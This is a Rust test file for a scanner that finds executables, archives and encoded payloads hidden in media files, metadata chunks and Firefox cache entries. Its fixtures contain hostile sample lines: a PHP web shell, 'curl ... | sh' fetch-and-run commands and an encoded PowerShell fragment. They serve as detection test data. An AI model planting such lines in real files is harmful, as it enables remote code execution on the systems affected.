use super::*;

fn run(coverage: &Coverage, bytes: &[u8]) -> (Values, Metrics) {
    let mut v = Values::new();
    let mut m = Metrics::new();
    emit(bytes, coverage, &mut v, &mut m);
    (v, m)
}

fn stow(v: &Values) -> Vec<String> {
    v.get("media.hidden_content_kinds")
        .and_then(|x| x.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|x| x.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default()
}

fn fake_pe(body: usize) -> Vec<u8> {
    let mut out = vec![0u8; 0x40];
    out[0] = b'M';
    out[1] = b'Z';
    out[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    out.extend_from_slice(b"PE\0\0");
    out.extend(std::iter::repeat_n(0x41u8, body));
    out
}

#[test]
fn fully_claimed_container_is_valid_and_quiet() {
    let bytes = vec![0u8; 512];
    let mut c = Coverage::new("test", 8);
    c.claim(8, 512);
    let (v, m) = run(&c, &bytes);
    assert_eq!(v.get("media.valid").and_then(|x| x.as_bool()), Some(true));
    assert!(stow(&v).is_empty());
    assert_eq!(m.get("media.trailing_bytes"), Some(0.0));
    assert_eq!(m.get("media.gap_bytes"), Some(0.0));
    assert_eq!(m.get("media.hidden_bytes"), Some(0.0));
}

#[test]
fn appended_executable_is_named() {
    let mut bytes = vec![0u8; 256];
    bytes.extend_from_slice(&fake_pe(2048));
    let mut c = Coverage::new("test", 8);
    c.claim(8, 256);
    let (v, m) = run(&c, &bytes);
    assert_eq!(stow(&v), vec!["pe"]);
    assert!(m.get("media.trailing_bytes").unwrap() > 2000.0);
    assert_eq!(v.get("media.valid").and_then(|x| x.as_bool()), Some(false));
}

#[test]
fn interior_hole_is_measured_and_classified() {
    let mut bytes = vec![0u8; 128];
    bytes.extend_from_slice(b"PK\x03\x04payload riding in the hole");
    bytes.resize(1024, 0);
    let mut c = Coverage::new("test", 8);
    c.claim(8, 128);
    c.claim(600, 1024);
    let (v, m) = run(&c, &bytes);
    assert!(stow(&v).contains(&"zip".to_string()));
    assert!(m.get("media.gap_bytes").unwrap() > 400.0);
}

/// A freeform region (an ID3 comment, a PNG `tEXt`) legitimately holds
/// text, so text there is not concealment and its size is not concealed
/// space — but an executable signature in it still is.
#[test]
fn freeform_region_allows_text_but_not_executables() {
    let mut bytes = vec![0u8; 64];
    bytes.extend_from_slice(b"Copyright 2026 Example. All rights reserved. Comment field.");
    bytes.resize(512, 0);
    let mut c = Coverage::new("test", 8);
    c.claim(8, 64);
    c.claim_freeform(64, 200);
    c.claim(200, 512);
    let (v, m) = run(&c, &bytes);
    assert!(stow(&v).is_empty());
    assert_eq!(m.get("media.hidden_bytes"), Some(0.0));

    let mut bytes = vec![0u8; 64];
    bytes.extend_from_slice(&fake_pe(64));
    bytes.resize(512, 0);
    let mut c = Coverage::new("test", 8);
    c.claim(8, 64);
    c.claim_freeform(64, 300);
    c.claim(300, 512);
    let (v, _) = run(&c, &bytes);
    assert_eq!(stow(&v), vec!["pe"]);
}

#[test]
fn substituted_encoded_trailer_reports_encoded_text_and_token_len() {
    let mut bytes = vec![0u8; 256];
    bytes.extend_from_slice(b"CACHE_START:");
    // Substituted Base64 (`!` for `A`) breaks strict base64 alphabet (>2% `!`)
    // but still forms one unbroken printable token past the container end.
    bytes.extend(
        std::iter::repeat_n(b"xK!mP!qR!vW!nB!z", 512)
            .flatten()
            .copied(),
    );
    let mut c = Coverage::new("jpeg", 2);
    c.claim(2, 256);
    let (v, m) = run(&c, &bytes);
    assert_eq!(
        v.get("media.trailing_content_kind")
            .and_then(|x| x.as_str()),
        Some("encoded_text")
    );
    assert!(m.get("media.trailing_longest_text_run_bytes").unwrap() >= 8192.0);
}

#[test]
fn unrecognized_container_reports_content_kind() {
    let mut blob = Vec::new();
    let mut x: u32 = 0x1234_5678;
    while blob.len() < 4096 {
        x = x.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
        blob.extend_from_slice(&x.to_le_bytes());
    }
    let (v, _) = run(&Coverage::unrecognized(), &blob);
    assert_eq!(
        v.get("media.content_kind").and_then(|x| x.as_str()),
        Some("high_entropy")
    );
    assert_eq!(v.get("media.valid").and_then(|x| x.as_bool()), Some(false));
}

#[test]
fn mz_without_pe_signature_is_not_an_executable() {
    let mut bytes = vec![0u8; 64];
    let mut noise = vec![0u8; 2048];
    noise[100] = b'M';
    noise[101] = b'Z';
    bytes.extend_from_slice(&noise);
    let mut c = Coverage::new("test", 8);
    c.claim(8, 64);
    let (v, _) = run(&c, &bytes);
    assert!(!stow(&v).contains(&"pe".to_string()));
}

#[test]
fn declared_length_shorter_than_file_hides_the_remainder() {
    let mut bytes = vec![0u8; 256];
    bytes.extend_from_slice(&fake_pe(1024));
    let mut c = Coverage::new("test", 8);
    c.claim(8, 256);
    c.declared_len = Some(256);
    let (v, m) = run(&c, &bytes);
    assert_eq!(stow(&v), vec!["pe"]);
    assert!(m.get("media.trailing_bytes").unwrap() > 1000.0);
}

#[test]
fn alignment_padding_is_not_a_hole() {
    let bytes = vec![0u8; 512];
    let mut c = Coverage::new("test", 8);
    c.claim(8, 100);
    c.claim(102, 512); // two bytes of pad-to-even between regions
    let (_, m) = run(&c, &bytes);
    assert_eq!(m.get("media.gap_bytes"), Some(0.0));
}

fn compressed_gzip(data: &[u8]) -> Vec<u8> {
    use std::io::Write;
    let mut encoder = flate2::GzBuilder::new()
        .filename("payload.txt")
        .comment("carrier regression")
        .write(Vec::new(), flate2::Compression::default());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

#[test]
fn invalid_gzip_header_in_claimed_metadata_is_not_an_archive() {
    // Bytes observed inside the valid zTXt stream of ws-about-codecs.png.
    // 0x8e sets reserved gzip flags, so this is not a gzip header.
    let mut bytes = vec![0u8; 64];
    bytes.extend_from_slice(b"\x1f\x8b\x08\x8e\x9f\xd4\x9b\x17\x23\x39\x83\xa4");
    bytes.resize(512, 0);
    let mut coverage = Coverage::new("test", 8);
    coverage.claim(8, 64);
    coverage.claim_freeform(64, 512);
    let (values, metrics) = run(&coverage, &bytes);
    assert!(!stow(&values).contains(&"gzip".to_string()));
    assert_eq!(metrics.get("media.hidden_bytes"), Some(0.0));
}

#[test]
fn gzip_stowaway_survives_padding_optional_headers_and_bad_magic() {
    let gzip = compressed_gzip(b"printf 'carrier regression\\n'; id; uname -s\n");
    let mut region = b"padding\x1f\x8b\x08\x8e invalid candidate; ".to_vec();
    region.extend_from_slice(&gzip);
    assert_eq!(classify_region(&region), Some("gzip"));
    let mut bytes = vec![0u8; 64];
    bytes.extend_from_slice(&region);
    let mut coverage = Coverage::new("test", 8);
    coverage.claim_freeform(8, bytes.len() as u64);
    assert!(stow(&run(&coverage, &bytes).0).contains(&"gzip".to_string()));
}

#[test]
fn gzip_magic_requires_a_valid_stream_and_small_member_checksum() {
    assert_ne!(classify_region(b"prefix\x1f\x8b\x08"), Some("gzip"));
    let mut gzip = compressed_gzip(b"ordinary compressed data");
    assert_eq!(classify_region(&gzip), Some("gzip"));
    let checksum = gzip.len() - 8;
    *gzip.get_mut(checksum).unwrap() ^= 1;
    assert_ne!(classify_region(&gzip), Some("gzip"));
}

#[test]
fn large_gzip_is_probed_with_bounded_output() {
    let gzip = compressed_gzip(&vec![b'A'; 1024 * 1024]);
    assert_eq!(classify_region(&gzip), Some("gzip"));
}

#[test]
fn cab_ascii_inside_diagram_metadata_is_not_an_archive() {
    let region = b"diagram=MSCF%2BsrsQL1eNarNwQrSK3R%2B7j3Vch%2BMhE";
    assert!(!find_cab(region));
    assert_ne!(classify_region(region), Some("cab"));
}

#[test]
fn cabinet_candidate_requires_bounded_header_and_searches_past_false_magic() {
    let mut cab = vec![0u8; 36];
    cab[..4].copy_from_slice(b"MSCF");
    cab[8..12].copy_from_slice(&36u32.to_le_bytes());
    cab[16..20].copy_from_slice(&36u32.to_le_bytes());
    cab[24..26].copy_from_slice(&[3, 1]);
    assert_eq!(classify_region(&cab), Some("cab"));
    let mut padded = b"MSCF not a cabinet; padding ".to_vec();
    padded.extend_from_slice(&cab);
    assert_eq!(classify_region(&padded), Some("cab"));
    cab[8..12].copy_from_slice(&37u32.to_le_bytes());
    assert!(!find_cab(&cab));
    cab[8..12].copy_from_slice(&36u32.to_le_bytes());
    cab[16..20].copy_from_slice(&37u32.to_le_bytes());
    assert!(!find_cab(&cab));
    assert!(!find_cab(b"MSCF"));
}

#[test]
fn trailer_kind_is_distinct_from_claimed_metadata_and_interior_holes() {
    let pe = fake_pe(1024);
    let mut bytes = vec![0; 64];
    bytes.extend_from_slice(&pe);
    let end = bytes.len();
    bytes.extend_from_slice(b"ordinary unframed trailing text without an executable");
    bytes.extend_from_slice(b" and sufficient length to exceed the coverage floor");
    let mut coverage = Coverage::new("test", 8);
    coverage.claim(8, 64);
    coverage.claim_freeform(64, end as u64);
    let (values, _) = run(&coverage, &bytes);
    assert!(stow(&values).contains(&"pe".to_string()));
    assert_eq!(
        values.get("media.trailing_content_kind"),
        Some(&serde_json::json!("text"))
    );

    // A program in an interior hole is likewise not a program in the tail.
    coverage.claims.clear();
    coverage.claim(end as u64 - 16, end as u64);
    let (values, _) = run(&coverage, &bytes);
    assert!(stow(&values).contains(&"pe".to_string()));
    assert_eq!(
        values.get("media.trailing_content_kind"),
        Some(&serde_json::json!("text"))
    );
}

#[test]
fn executable_trailer_retains_location_when_metadata_is_ordinary() {
    let mut bytes = vec![0; 64];
    bytes.extend_from_slice(&fake_pe(1024));
    let mut coverage = Coverage::new("test", 8);
    coverage.claim(8, 64);
    let (values, _) = run(&coverage, &bytes);
    assert_eq!(
        values.get("media.trailing_content_kind"),
        Some(&serde_json::json!("pe"))
    );
}

#[test]
fn no_trailer_kind_is_invented_for_covered_or_opaque_unrecognized_data() {
    let bytes = vec![0; 512];
    let mut coverage = Coverage::new("test", 8);
    coverage.claim(8, bytes.len() as u64);
    assert!(
        run(&coverage, &bytes)
            .0
            .get("media.trailing_content_kind")
            .is_none()
    );
    assert!(
        run(&Coverage::unrecognized(), &bytes)
            .0
            .get("media.trailing_content_kind")
            .is_none()
    );
    let mut high = vec![0; 64];
    high.extend((0..=255u8).cycle().take(2048));
    coverage.claims.clear();
    coverage.claim(8, 64);
    assert_eq!(
        run(&coverage, &high).0.get("media.trailing_content_kind"),
        Some(&serde_json::json!("high_entropy"))
    );
}

/// `periods` 16-byte gzip headers, each followed by a stored deflate block
/// whose 11 data bytes reach the next one's stored-block header, so every
/// header starts a chain that inflates to the next forced error, placed
/// every `window` periods.
fn chained_gzip_decoys(periods: usize, window: usize) -> Vec<u8> {
    let mut region = Vec::with_capacity(periods * 16);
    for i in 0..periods {
        region.extend_from_slice(b"\x1f\x8b\x08\0\0\0\0\0\0\xff");
        // A stored block (`BTYPE` 00) of 11 bytes, or a reserved block type
        // (`BTYPE` 11) that ends every chain running into it.
        let block = if i % window == window - 1 { 0x06 } else { 0x00 };
        region.extend_from_slice(&[block, 11, 0, !11, 0xff, 0]);
    }
    region
}

/// Every decoy header inflates thousands of bytes before its chain errors,
/// so probing each in turn cost a thousand times the region: 1 MiB took
/// seconds. The probes together spend the region's budget and stop.
#[test]
fn chained_gzip_decoys_spend_one_budget() {
    let region = chained_gzip_decoys(1 << 16, 4096);
    // One decoy alone inflates up to the window's error.
    let mut one = u64::MAX;
    assert!(!find_gzip(region.get(..16 * 4096).unwrap(), &mut one));
    assert!(u64::MAX - one > 16 * 4096);
    let mut budget = gzip_probe_budget(region.len());
    assert_eq!(classify_region_within(&region, &mut budget), None);
    assert_eq!(budget, 0);
    // A real member is still found while the budget lasts.
    let gzip = compressed_gzip(b"payload");
    let mut budget = gzip_probe_budget(gzip.len());
    assert_eq!(classify_region_within(&gzip, &mut budget), Some("gzip"));
    assert!(budget > 0);
}

#[test]
fn freeform_metadata_tracks_max_printable_token_for_webp_and_gif() {
    // WebP with a 20 KiB unbroken substituted-Base64 payload inside an EXIF chunk.
    let payload: Vec<u8> = b"xK9mP2qR7vW4nB8z!@#$"
        .iter()
        .copied()
        .cycle()
        .take(20_480)
        .collect();
    let mut webp = b"RIFF".to_vec();
    let riff_size = (4 + 8 + payload.len()) as u32;
    webp.extend_from_slice(&riff_size.to_le_bytes());
    webp.extend_from_slice(b"WEBPEXIF");
    webp.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    webp.extend_from_slice(&payload);
    let cov = crate::formats::containers::riff(&webp);
    let (_, m) = run(&cov, &webp);
    assert_eq!(m.get("media.trailing_bytes"), Some(0.0));
    assert!(
        m.get("media.metadata_longest_text_run_bytes")
            .unwrap_or(0.0)
            >= 20_480.0,
        "expected WebP EXIF freeform token >= 20480, got {:?}",
        m.get("media.metadata_longest_text_run_bytes")
    );

    // GIF with a 20 KiB unbroken payload split across 255-byte comment sub-blocks.
    let mut gif = b"GIF89a\x01\x00\x01\x00\x00\x00\x00".to_vec();
    gif.extend_from_slice(&[0x21, 0xFE]);
    for chunk in payload.chunks(255) {
        gif.push(chunk.len() as u8);
        gif.extend_from_slice(chunk);
    }
    gif.push(0x00); // sub-block terminator
    gif.push(0x3B); // GIF trailer
    let cov = crate::formats::containers::gif(&gif);
    let (_, m) = run(&cov, &gif);
    assert_eq!(m.get("media.trailing_bytes"), Some(0.0));
    assert!(
        m.get("media.metadata_longest_text_run_bytes")
            .unwrap_or(0.0)
            >= 20_480.0,
        "expected GIF comment freeform token >= 20480, got {:?}",
        m.get("media.metadata_longest_text_run_bytes")
    );

    // Wrapped prose in a WebP XMP chunk stays small.
    let prose: Vec<u8> = b"normal comment line with spaces and words\n"
        .iter()
        .copied()
        .cycle()
        .take(20_480)
        .collect();
    let mut webp_prose = b"RIFF".to_vec();
    let riff_size = (4 + 8 + prose.len()) as u32;
    webp_prose.extend_from_slice(&riff_size.to_le_bytes());
    webp_prose.extend_from_slice(b"WEBPXMP ");
    webp_prose.extend_from_slice(&(prose.len() as u32).to_le_bytes());
    webp_prose.extend_from_slice(&prose);
    let cov = crate::formats::containers::riff(&webp_prose);
    let (_, m) = run(&cov, &webp_prose);
    assert!(
        m.get("media.metadata_longest_text_run_bytes")
            .unwrap_or(9999.0)
            < 100.0,
        "expected wrapped prose token < 100, got {:?}",
        m.get("media.metadata_longest_text_run_bytes")
    );
}

/// A `cache2` entry: the image, then the metadata Firefox appends.
fn firefox_cache_entry(image: &[u8], elements: &[u8]) -> Vec<u8> {
    let key = b":https://example.com/a.png";
    let mut out = image.to_vec();
    out.extend_from_slice(&[0x5a; 4]); // metadata checksum
    out.extend_from_slice(&[0x5a; 2]); // one content chunk checksum
    let key_len = u32::try_from(key.len()).unwrap();
    for word in [4, 1, 0, 0, 0, 0, key_len, 0] {
        out.extend_from_slice(&u32::to_be_bytes(word));
    }
    out.extend_from_slice(key);
    out.push(0);
    out.extend_from_slice(elements);
    out.extend_from_slice(&u32::to_be_bytes(4));
    out.extend_from_slice(&u32::try_from(image.len()).unwrap().to_be_bytes());
    out
}

#[test]
fn firefox_cache_metadata_is_not_part_of_the_image() {
    let image = [0x11u8; 300];
    let mut values = Values::default();
    let entry = firefox_cache_entry(
        &image,
        b"request-method\0GET\0response-head\0HTTP/2 200\r\n\0",
    );
    assert_eq!(without_firefox_cache_metadata(&entry, &mut values), image);
    // Older releases do not repeat the version.
    let mut older = entry.clone();
    older.drain(entry.len() - 8..entry.len() - 4);
    assert_eq!(without_firefox_cache_metadata(&older, &mut values), image);
    assert_eq!(
        values.get("media.cache_metadata").and_then(|v| v.as_str()),
        Some("firefox")
    );
}

#[test]
fn bytes_that_only_resemble_cache_metadata_stay_in_the_image() {
    let mut values = Values::default();
    let image = [0x11u8; 300];
    // Binary where Firefox writes text.
    let binary = firefox_cache_entry(&image, b"alt-data\0MZ\x90\x01\x02\0");
    assert_eq!(without_firefox_cache_metadata(&binary, &mut values), binary);
    // A final word that is not the image's length.
    let mut moved = firefox_cache_entry(&image, b"request-method\0GET\0");
    let last = moved.len() - 1;
    moved[last] ^= 1;
    assert_eq!(without_firefox_cache_metadata(&moved, &mut values), moved);
    assert!(values.get("media.cache_metadata").is_none());
    // A payload in front of the metadata is still past the image.
    let mut padded = image.to_vec();
    padded.extend_from_slice(&fake_pe(512));
    let entry = firefox_cache_entry(&padded, b"request-method\0GET\0");
    assert_eq!(without_firefox_cache_metadata(&entry, &mut values), padded);
}

#[test]
fn payload_in_forged_cache_metadata_is_measured_as_appended() {
    let image = [0x11u8; 300];
    let high: Vec<u8> = (0..4096u32).map(|i| 0x80 | (i * 37) as u8).collect();
    let payloads: [&[u8]; 5] = [
        b"<?php system($_GET['c']); ?>",
        b"<?PHP\nsystem($_GET['c']); ?>",
        b"\n#!/bin/sh\ncurl http://example.com/x | sh\n",
        b"PK\x7f\x7f \x7fELF",
        &high,
    ];
    for payload in payloads {
        let mut elements = b"response-head\0".to_vec();
        elements.extend_from_slice(payload);
        elements.push(0);
        let entry = firefox_cache_entry(&image, &elements);
        let mut values = Values::default();
        assert_eq!(without_firefox_cache_metadata(&entry, &mut values), entry);
        assert!(values.get("media.cache_metadata").is_none());
    }
}

#[test]
fn strings_of_cache_metadata_are_still_extracted() {
    // The smallest JPEG the walker accepts, then metadata naming a command.
    let entry = firefox_cache_entry(
        b"\xff\xd8\xff\xd9",
        b"response-head\0powershell -enc SQBFAFgA\0",
    );
    let mut values = Values::default();
    let mut strings = crate::output::Strings::default();
    let mut metrics = Metrics::default();
    crate::formats::jpeg::extract(&entry, &mut values, &mut strings, &mut metrics);
    assert!(values.get("media.cache_metadata").is_some());
    assert!(
        strings
            .text
            .iter()
            .any(|s| s.value.contains("powershell -enc"))
    );
}

/// One byte value repeated is padding: measured, but not called content.
#[test]
fn a_repeated_byte_is_padding_not_content() {
    let image = vec![0x80u8; 64];
    let mut coverage = Coverage::new("test", 8);
    coverage.claim(8, 64);
    for (trailer, padding) in [
        (vec![b' '; 300], 300.0),
        (vec![0u8; 300], 300.0),
        // Blanks that vary can spell something.
        (b" \t".repeat(150), 0.0),
        (b"curl evil | sh; ".repeat(20), 0.0),
    ] {
        let (v, m) = run(&coverage, &[image.as_slice(), &trailer].concat());
        assert_eq!(m.get("media.trailing_padding_bytes"), Some(padding));
        assert_eq!(stow(&v).is_empty(), padding > 0.0);
        assert!(m.get("media.trailing_bytes").unwrap() > 290.0);
    }
    let (_, m) = run(&coverage, &image);
    assert_eq!(m.get("media.trailing_padding_bytes"), Some(0.0));
}
